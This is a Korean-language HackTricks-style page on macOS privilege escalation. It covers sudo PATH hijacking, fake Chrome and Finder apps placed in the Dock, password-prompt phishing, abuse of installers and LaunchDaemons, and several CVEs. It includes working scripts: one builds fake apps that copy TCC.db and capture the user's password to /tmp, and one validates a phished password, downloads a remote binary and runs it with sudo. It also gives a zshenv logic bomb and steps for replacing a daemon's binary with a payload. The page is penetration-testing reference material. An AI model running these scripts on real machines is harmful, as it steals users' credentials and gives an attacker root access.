# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>macOS 권한 상승

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>TCC 권한 상승

TCC 권한 상승을 찾으러 오셨다면 다음으로 이동하세요:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Linux 권한 상승

Linux 또는 다른 유닉스 계열 시스템에 영향을 미치는 많은 권한 상승 기법은 macOS에도 적용됩니다. 다음을 참조하세요:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>사용자 상호작용

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo 가로채기

원본은 [Linux 권한 상승 게시물의 Sudo 하이재킹 기법](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking)에서 확인할 수 있습니다.

그러나 macOS는 **사용자가** **`PATH`** 를 유지한 채 **`sudo`** 를 실행합니다. 즉, 이 공격을 수행하는 또 다른 방법은 피해자가 **sudo를 실행할 때** 실행할 다른 **바이너리를 하이재킹하는 것**입니다:

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

터미널을 사용하는 사용자는 **Homebrew를 설치했을 가능성이 매우 높다**는 점에 유의하세요. 따라서 **`/opt/homebrew/bin`** 의 바이너리를 하이재킹할 수 있습니다.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Dock 사칭

**사회공학**을 이용하면 Dock에서 **예를 들어 Google Chrome인 것처럼 가장**한 뒤 실제로는 자체 스크립트를 실행할 수 있습니다:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
몇 가지 제안:

- Dock에 Chrome이 있는지 확인하고, 있다면 해당 항목을 **제거**한 다음 Dock 배열의 **같은 위치에** **가짜** **Chrome 항목을 추가**하세요.

<details>
<summary>Chrome Dock 사칭 스크립트</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
몇 가지 제안:

- **Dock에서 Finder를 제거할 수 없으므로** Dock에 추가하려면 가짜 Finder를 실제 Finder 바로 옆에 둘 수 있습니다. 이렇게 하려면 **가짜 Finder 항목을 Dock 배열의 맨 앞에 추가**해야 합니다.
- 또 다른 방법은 Dock에 두지 않고 그냥 여는 것입니다. "Finder가 Finder를 제어하려고 함"이라는 메시지는 그다지 이상하지 않습니다.
- 끔찍한 대화상자로 비밀번호를 묻지 않고 **루트 권한으로 상승하는** 또 다른 방법은 Finder가 권한이 필요한 작업을 수행하기 위해 실제로 비밀번호를 묻게 하는 것입니다:
  - Finder에 새 **`sudo`** 파일을 **`/etc/pam.d`** 에 복사하도록 요청합니다(비밀번호를 묻는 대화상자에는 "Finder가 sudo를 복사하려고 합니다"라고 표시됩니다).
  - Finder에 새 **Authorization Plugin**을 복사하도록 요청합니다(파일 이름을 지정하면 비밀번호를 묻는 대화상자에 "Finder가 Finder.bundle을 복사하려고 합니다"라고 표시되도록 할 수 있습니다).

<details>
<summary>Finder Dock 사칭 스크립트</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>비밀번호 입력창 피싱 + sudo 재사용

멀웨어는 사용자의 상호작용을 악용해 **sudo 권한이 있는 비밀번호를 탈취**한 뒤, 이를 프로그램 방식으로 재사용하는 경우가 많습니다. 일반적인 흐름은 다음과 같습니다.

1. `whoami`로 로그인한 사용자를 식별합니다.
2. **비밀번호 입력을 반복해서 요청**하다가 `dscl . -authonly "$user" "$pw"`가 성공을 반환하면 멈춥니다.
3. 자격 증명을 캐시에 저장하고(예: `/tmp/.pass`) `sudo -S`를 사용해 권한이 필요한 작업을 수행합니다(표준 입력으로 비밀번호 전달).

간단한 체인 예시:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

탈취한 비밀번호는 이후 **`xattr -c`로 Gatekeeper 격리를 해제**하거나, LaunchDaemon 및 기타 권한이 필요한 파일을 복사하거나, 추가 단계를 비대화형으로 실행하는 데 재사용될 수 있습니다.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>PAM을 통한 탈취한 비밀번호 검증

기본 앱처럼 보이는 보안 텍스트 입력창에서 계정 비밀번호 후보를 수집한 다음, `dscl`, `security` 또는 `osascript`를 실행하는 대신 프로세스 내에서 PAM을 통해 검증할 수 있습니다. 호출자는 `pam_start`로 PAM 트랜잭션을 시작하고, 대화형 콜백을 통해 비밀번호 후보를 전달한 다음 `pam_authenticate`를 호출하고 `pam_end`로 트랜잭션을 종료합니다. 검증에 실패하면 비밀번호 입력란으로 돌아갈 수 있고, 성공하면 별도의 검증 프로세스를 시작하지 않고도 비밀번호가 확인됩니다. PAM 인증만으로는 호출자의 **권한이 상승하지 않으며** , 권한이 필요한 작업이 허용되지도 않습니다.<sup>[[9]](#references)[[10]](#references)</sup>

로그인 비밀번호와 키체인 비밀번호가 같다면, 탈취한 비밀번호를 현재 키체인 비밀번호가 필요한 작업에도 사용할 수 있습니다. [키체인 ACL 및 파티션 목록 제약](../macos-red-teaming/macos-keychain.md)을 참조하세요.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>최신 macOS 전용 공격 벡터(2023~2026년)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>사용 가능한 상태로 남아 있는 더 이상 사용되지 않는 `AuthorizationExecuteWithPrivileges`

`AuthorizationExecuteWithPrivileges`는 10.7에서 더 이상 사용되지 않도록 지정되었지만 **Sonoma/Sequoia에서도 여전히 작동합니다**. 여러 상용 업데이트 프로그램은 신뢰할 수 없는 경로와 함께 `/usr/libexec/security_authtrampoline`을 호출합니다. 대상 바이너리를 사용자가 쓸 수 있다면 트로이 목마를 심고 정상적인 인증창을 이용할 수 있습니다:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

그럴듯한 비밀번호 대화상자를 표시하려면 위의 **위장 기법**과 함께 사용하세요.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>권한 헬퍼 / XPC 조사

최신 서드파티 macOS 권한 상승 취약점 상당수는 같은 패턴을 따릅니다. **root LaunchDaemon**이 **`/Library/PrivilegedHelperTools`** 에 있는 **Mach/XPC 서비스**를 노출하고, 헬퍼는 클라이언트를 **검증하지 않거나**, 클라이언트를 **너무 늦게** 검증하거나(PID 경쟁 상태), **사용자가 제어하는 경로/스크립트**를 처리하는 **root 메서드**를 노출합니다. VPN 클라이언트, 게임 런처 및 업데이트 프로그램에서 최근 발견된 여러 헬퍼 취약점이 바로 이 유형입니다.<sup>[[2]](#references)</sup>

빠른 초기 분류 체크리스트:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

특히 다음과 같은 헬퍼에 주의하세요.

- 작업이 `launchd`에 로드된 채로 남아 있어 **제거 후에도** 계속 요청을 받아들이는 헬퍼
- **`/Applications/...`** 또는 루트가 아닌 사용자가 쓸 수 있는 다른 경로에서 스크립트를 실행하거나 설정을 읽는 헬퍼
- **PID 기반** 또는 **번들 ID만 사용하는** 피어 검증에 의존하며, 이 검증은 경쟁 조건 공격에 취약할 수 있습니다

헬퍼 권한 부여 버그에 관한 자세한 내용은 [이 페이지](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md)를 확인하세요.

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>루트 셸에 전달되는 파일 시스템 경로

권한이 높은 파일 모니터링 에이전트는 이벤트의 `srcFile` 또는 `trgfile` 경로를 명령어에 넣고 `NSTask`를 `/bin/bash -c`로 실행하면 일반적인 파일 생성을 코드 실행으로 바꿀 수 있습니다. 보고된 Proofpoint ITM macOS 에이전트 버전 4.4.3.148–5.0.1에서는 OneDrive 알려진 폴더 이동(KFM)이 관리 대상 `~/Documents` 또는 `~/Desktop`의 변경 사항을 보고할 때 루트 권한의 FAM 서비스가 이렇게 처리했습니다. 경로를 큰따옴표로 묶어도 **보호되지** 않습니다. Bash는 큰따옴표 안에서도 `$(...)`와 백틱을 여전히 평가합니다.<sup>[[11]](#references)</sup>

승인된 테스트에서는 FAM이 루트로 실행되고 OneDrive KFM 관리 디렉터리의 이벤트를 받는지 확인하세요. 제어할 파일 이름에는 셸 구문이 문자 그대로 포함되어야 하며, 파일을 만드는 셸에서 해당 구문을 실행해서는 안 됩니다. 파일 이름에는 `/`를 넣을 수 없으므로 경로를 포함하는 치환 구문을 파일 이름 하나로 사용할 수 없습니다. 표식 파일의 소유권으로 추정하지 말고 서비스의 실제 유효 사용자 권한을 확인하세요.<sup>[[11]](#references)</sup>

**작동하지 않는 파일 이름 프로브:** 아래 예시는 의도한 파일을 만들지 않습니다. 리터럴 치환 구문의 `/`는 파일 이름의 일부가 아니라 경로 구분자로 처리되므로, 최종 읽기로는 루트 권한 실행을 입증할 수 없습니다.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

같은 경로-셸 처리 오류는 `.docx`, `.xlsx`, `.pptx` 파일의 Microsoft Information Protection(MIP) 레이블을 확인할 때도 발생했습니다. `OITMIPLabels.initWithFile:`은 `/usr/bin/file`용 셸 명령을 구성했고, `getXMLFromDoc:`은 `unzip -p` 및 `docProps/custom.xml`용 명령을 구성했습니다. 이는 별개의 익스플로잇 원시 기능이 아니라 **같은 인젝션의 대체 트리거**입니다. 테스트하기 전에 레이블 처리 기능이 제어된 파일을 실제로 처리하는지 확인하세요.<sup>[[11]](#references)</sup>

바이너리를 검토할 때 ARM64 Mach-O 에이전트에서 `NSTask setLaunchPath:` 호출 지점을 살펴보고, `/bin/bash` 문자열의 사용처를 추적한 다음, `NSString stringWithFormat:`에 전달되는 인수를 파일 시스템 이벤트 또는 문서 경로까지 거슬러 올라가 확인하세요. `fs_usage`를 사용해 파일 생성, FileProvider 전달, 서비스 처리를 서로 연관 지어 확인하세요. 보고된 메서드들은 셸을 실행하는 패턴을 공유했습니다. 추적의 기본 사항은 [macOS 앱 검사](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage)를 참조하세요.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>PackageKit 스크립트 환경 상속 (CVE-2024-27822)

Apple이 **Sonoma 14.5**, **Ventura 13.6.7** 및 **Monterey 12.7.5**에서 이를 수정하기 전까지, 사용자가 시작한 **`Installer.app`** / **`PackageKit.framework`** 를 통한 설치는 **현재 사용자의 환경에서 PKG 스크립트를 root 권한으로 실행할** 수 있었습니다. 즉, 패키지에서 **`#!/bin/zsh`** 를 사용하면 피해자가 패키지를 설치할 때 공격자의 **`~/.zshenv`** 을 불러와 **root** 권한으로 실행할 수 있었습니다.<sup>[[3]](#references)</sup>

이는 특히 **로직 폭탄**으로 악용하기 좋습니다. 사용자의 계정에 발판을 마련하고 쓰기 가능한 셸 시작 파일만 확보한 뒤, 사용자가 취약한 **zsh 기반** 설치 프로그램을 실행할 때까지 기다리면 됩니다. 이는 일반적으로 **MDM/Munki** 배포에는 적용되지 **않습니다** . 해당 배포는 root 사용자의 환경에서 실행되기 때문입니다.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

설치 프로그램에 특화된 악용 사례를 자세히 알아보려면 [이 페이지](macos-files-folders-and-binaries/macos-installers-abuse.md)도 확인하세요.

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>`.localized`를 통한 설치 대상 충돌

일부 서드파티 설치 프로그램은 실행 파일의 경로를 `/Applications/Target.app`으로 고정해 참조하는 root 권한 LaunchDaemon을 등록합니다. 공격자가 먼저 **다른 번들 식별자**를 사용해 해당 번들을 만들 수 있다면, Installer는 미끼 번들을 그대로 두고 실제 앱을 `/Applications/Target.localized/Target.app`에 배치할 수 있습니다. 데몬은 여전히 원래 경로를 가리킵니다. 따라서 미끼 번들 안에 있는 공격자 제어 실행 파일이 나중에 root 권한으로 실행될 수 있습니다.<sup>[[8]](#references)</sup>

중요한 전제 조건은 다음과 같습니다.<sup>[[8]](#references)</sup>

1. 공격자가 예상되는 애플리케이션 경로를 만들거나 제어할 수 있습니다.
2. 패키지가 충돌하는 번들을 제거하지 않습니다.
3. 권한이 필요한 작업에서 해당 번들 내부의 하드 코딩된 경로를 사용합니다.
4. 사용자 또는 MDM 워크플로가 패키지를 설치하고 작업을 등록합니다.

다음 섹션의 열거 루프를 사용해 위치가 변경된 번들을 찾은 다음 LaunchDaemon 대상 경로를 검토하세요.<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

더 안전한 설치 프로그램은 최종 번들 위치를 확인하고 권한이 필요한 실행 파일을 `/Library/PrivilegedHelperTools`와 같은 root 소유 위치에 둡니다. 또한 작업을 등록하거나 시작하기 전에 소유권과 코드 서명을 확인해야 합니다.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>쓰기 가능한 LaunchDaemon 대상 하이재킹

LaunchDaemon plist는 root 소유일 수 있지만, 해당 plist의 `Program` 또는 `ProgramArguments`의 첫 번째 항목이 사용자가 쓸 수 있는 디렉터리를 가리킬 수 있습니다. 실행 파일의 권한만 보지 말고 **전체 경로**를 확인하세요. 상위 디렉터리에 쓰기 권한이 있으면 공격자는 root 소유 실행 파일의 이름을 바꾼 뒤 같은 경로에 대체 파일을 만들 수 있습니다. 작업이 다음에 시작될 때 대체 파일이 root 권한으로 실행됩니다. 재부팅하거나 서비스를 정상적으로 다시 시작하는 것만으로도 충분합니다. 공격자는 시스템 도메인에서 `launchctl bootstrap`을 실행하기 위한 권한이 필요하지 않습니다.<sup>[[7]](#references)</sup>

각 대상과 그 직계 상위 항목을 먼저 열거하세요:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

파일이나 상위 항목에 쓰기 권한이 있으면 원본 바이너리를 보존하고 해당 경로의 파일을 실행 가능한 페이로드로 바꾸세요. 그런 다음 이미 로드된 데몬이 다시 시작될 때까지 기다리세요.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>XNU SMR 자격 증명 포인터 경쟁 조건(CVE-2025-24118)

취약한 `kauth_cred_proc_update` 경로는 SMR 리더가 잠금 없이 포인터를 읽는 동안 비원자적 `zalloc_ro_mut` API를 사용해 `proc_ro.p_ucred`를 업데이트했습니다. 공개 트리거는 특수하게 준비된 setgid 바이너리를 사용합니다. 한 스레드는 실제 그룹 ID와 유효 그룹 ID를 번갈아 전환하고, 다른 스레드는 `getgid()`와 같은 시스템 호출을 반복적으로 실행합니다.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

이를 완성된 루트 익스플로잇이 아니라 **경쟁 조건 프리미티브**로 간주하세요. 공개된 PoC는 자격 증명 포인터가 찢어지는 현상을 보여줍니다. 대개 커널 패닉으로 이어집니다. 연구자는 Intel에서만 손상을 재현했으며, 그 결과 생성되는 자격 증명 객체를 결정론적으로 제어하는 방법은 제시하지 않았습니다. Apple은 macOS 15.3에서 업데이트를 원자적 포인터 교환 방식으로 변경했습니다.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Migration Assistant를 통한 SIP 우회("Migraine", CVE-2023-32369)

이미 루트 권한이 있어도 SIP는 시스템 위치에 대한 쓰기를 차단합니다. **Migraine** 버그는 Migration Assistant 권한 `com.apple.rootless.install.heritable`을 악용해 SIP 우회 권한을 상속하는 자식 프로세스를 생성하고, 보호된 경로(예: `/System/Library/LaunchDaemons`)를 덮어씁니다.<sup>[[5]](#references)</sup> 공격 체인은 다음과 같습니다:

1. 실행 중인 시스템에서 루트 권한을 획득합니다.
2. 조작된 상태를 사용해 `systemmigrationd`를 트리거하여 공격자가 제어하는 바이너리를 실행합니다.
3. 상속된 권한을 사용해 SIP로 보호되는 파일을 수정하고, 재부팅 후에도 변경 사항을 유지합니다.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>NSPredicate/XPC 표현식 스머글링(CVE-2023-23530/23531 버그 유형)

여러 Apple 데몬은 XPC를 통해 **NSPredicate** 객체를 받고, 공격자가 제어할 수 있는 `expressionType` 필드만 검증합니다. 임의의 셀렉터를 평가하는 프레디케이트를 구성하면 **루트/시스템 XPC 서비스에서 코드 실행**을 달성할 수 있습니다(예: `coreduetd`, `contextstored`). 초기 앱 샌드박스 탈출과 결합하면 사용자 확인 없이 **권한 상승**이 가능합니다. 프레디케이트를 역직렬화하면서 견고한 방문자 검사를 적용하지 않는 XPC 엔드포인트를 찾아보세요.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - 루트 권한 상승

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC 우회 및 권한 상승

**모든 사용자** (권한이 제한된 사용자도 포함)는 `-o noowners`를 사용해 Time Machine 스냅샷을 생성하고 마운트한 뒤, 해당 스냅샷의 **모든 파일에 접근할 수** 있어 라이브 볼륨의 소유권 검사를 우회할 수 있습니다. 필요한 유일한 권한은 사용된 애플리케이션(예: `Terminal`)에 **전체 디스크 접근 권한** (`kTCCServiceSystemPolicyAllfiles`)이 있는 것입니다.

명령어와 전체 설명은 TCC 우회 페이지에서 확인할 수 있습니다:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>민감한 정보

이는 권한을 상승시키는 데 유용할 수 있습니다:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Pentest Partners - 2025년, 인포스틸러의 해](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: macOS용 AWS Client VPN의 로컬 권한 상승](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: macOS PackageKit 권한 상승](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Microsoft "Migraine" SIP 우회(CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center - macOS 및 iOS의 새로운 권한 상승 버그 유형(CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [LaunchDaemon 하이재킹: 안전하지 않은 폴더 권한을 통한 권한 상승 및 지속성 확보](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [.localized 디렉터리를 통한 macOS LPE](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer: 클립보드 관리자 앱으로 위장한 macOS 악성코드](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - 현미경으로 살펴본 MacSync](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Proofpoint ITM macOS FAM을 통한 루트 명령어 삽입](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
